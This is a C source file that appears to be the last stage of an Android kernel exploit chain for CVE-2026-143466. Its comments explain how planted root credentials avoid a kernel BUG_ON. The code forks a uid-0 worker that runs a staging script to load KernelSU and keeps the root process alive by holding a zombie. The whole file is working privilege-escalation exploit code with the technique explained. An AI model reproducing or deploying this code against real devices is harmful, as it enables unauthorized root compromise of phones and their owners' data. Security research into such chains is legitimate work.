/*
 * The CVE-2026-143466 chain's last step: turn the planted root into a real
 * KernelSU load.
 *
 * The engine stops here because the process it leaves behind is unusual: the
 * capability write landed on a live cred, so uid/euid are 0 while
 * task->real_cred still points at the original one.  A setuid() from that
 * state trips commit_creds()'s BUG_ON(task->cred != task->real_cred), so no
 * credential syscall is issued.  fork() runs copy_creds(), which hands the
 * worker a fresh cred with cred == real_cred, and that worker is therefore the
 * only place the stage script can run.
 *
 * The worker execs /data/local/tmp/ksu_stage.sh, which prints the KSU_LOADED /
 * KSU_STALE / KSU_MISSING lines the app scans.  The parent parks instead of
 * reaping it: the app keeps reading this process's output while the script
 * settles, and the held zombie keeps the uid-0 task alive instead of letting
 * the process vanish the moment the load starts.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>

#include "uar466.h"
#include "params/uar466_params.h"

void uar466_endgame(unsigned long cred, unsigned long slide)
{
    static const char kStage[] = "/data/local/tmp/ksu_stage.sh";

    fprintf(stderr, "[E] root: cred=%lx slide=%lx uid=%d euid=%d\n", cred,
            slide, (int)getuid(), (int)geteuid());
    fflush(stderr);

    if (geteuid() != 0)
    {
        fprintf(stderr, "[E] not euid 0; the capability write did not land\n");
        fflush(stderr);
        for (;;)
            pause();
    }

    /*
     * The stage script has to be written now, not earlier: it bakes in the
     * manager's ksud path, which is resolved with `cmd package` while this
     * process is still the launching user.  After this point the worker is
     * uid 0 and pm would answer for root instead.
     */
    if (!timer_ksu_stage_write(uar466_kp.ksu_kmi))
    {
        fprintf(stderr, "[E] cannot write %s: %s\n", kStage, strerror(errno));
        fflush(stderr);
        for (;;)
            pause();
    }

    {
        pid_t w = fork();

        if (w == 0)
        {
            static char *const envp[] = {
                (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
                (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
                (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
                NULL};
            char *const av[] = {(char *)"sh", (char *)kStage, NULL};

            execve("/system/bin/sh", av, envp);
            fprintf(stderr, "[E] exec %s failed: %s\n", kStage,
                    strerror(errno));
            _exit(127);
        }
        if (w < 0)
        {
            fprintf(stderr, "[E] fork failed: %s\n", strerror(errno));
            fflush(stderr);
            for (;;)
                pause();
        }
        fprintf(stderr, "[E] stage worker pid=%d\n", (int)w);
    }

    fflush(stderr);
    fprintf(stderr,
            "[E] stage running; parking without reap (zombie held)\n");
    fflush(stderr);
    for (;;)
        pause();
}
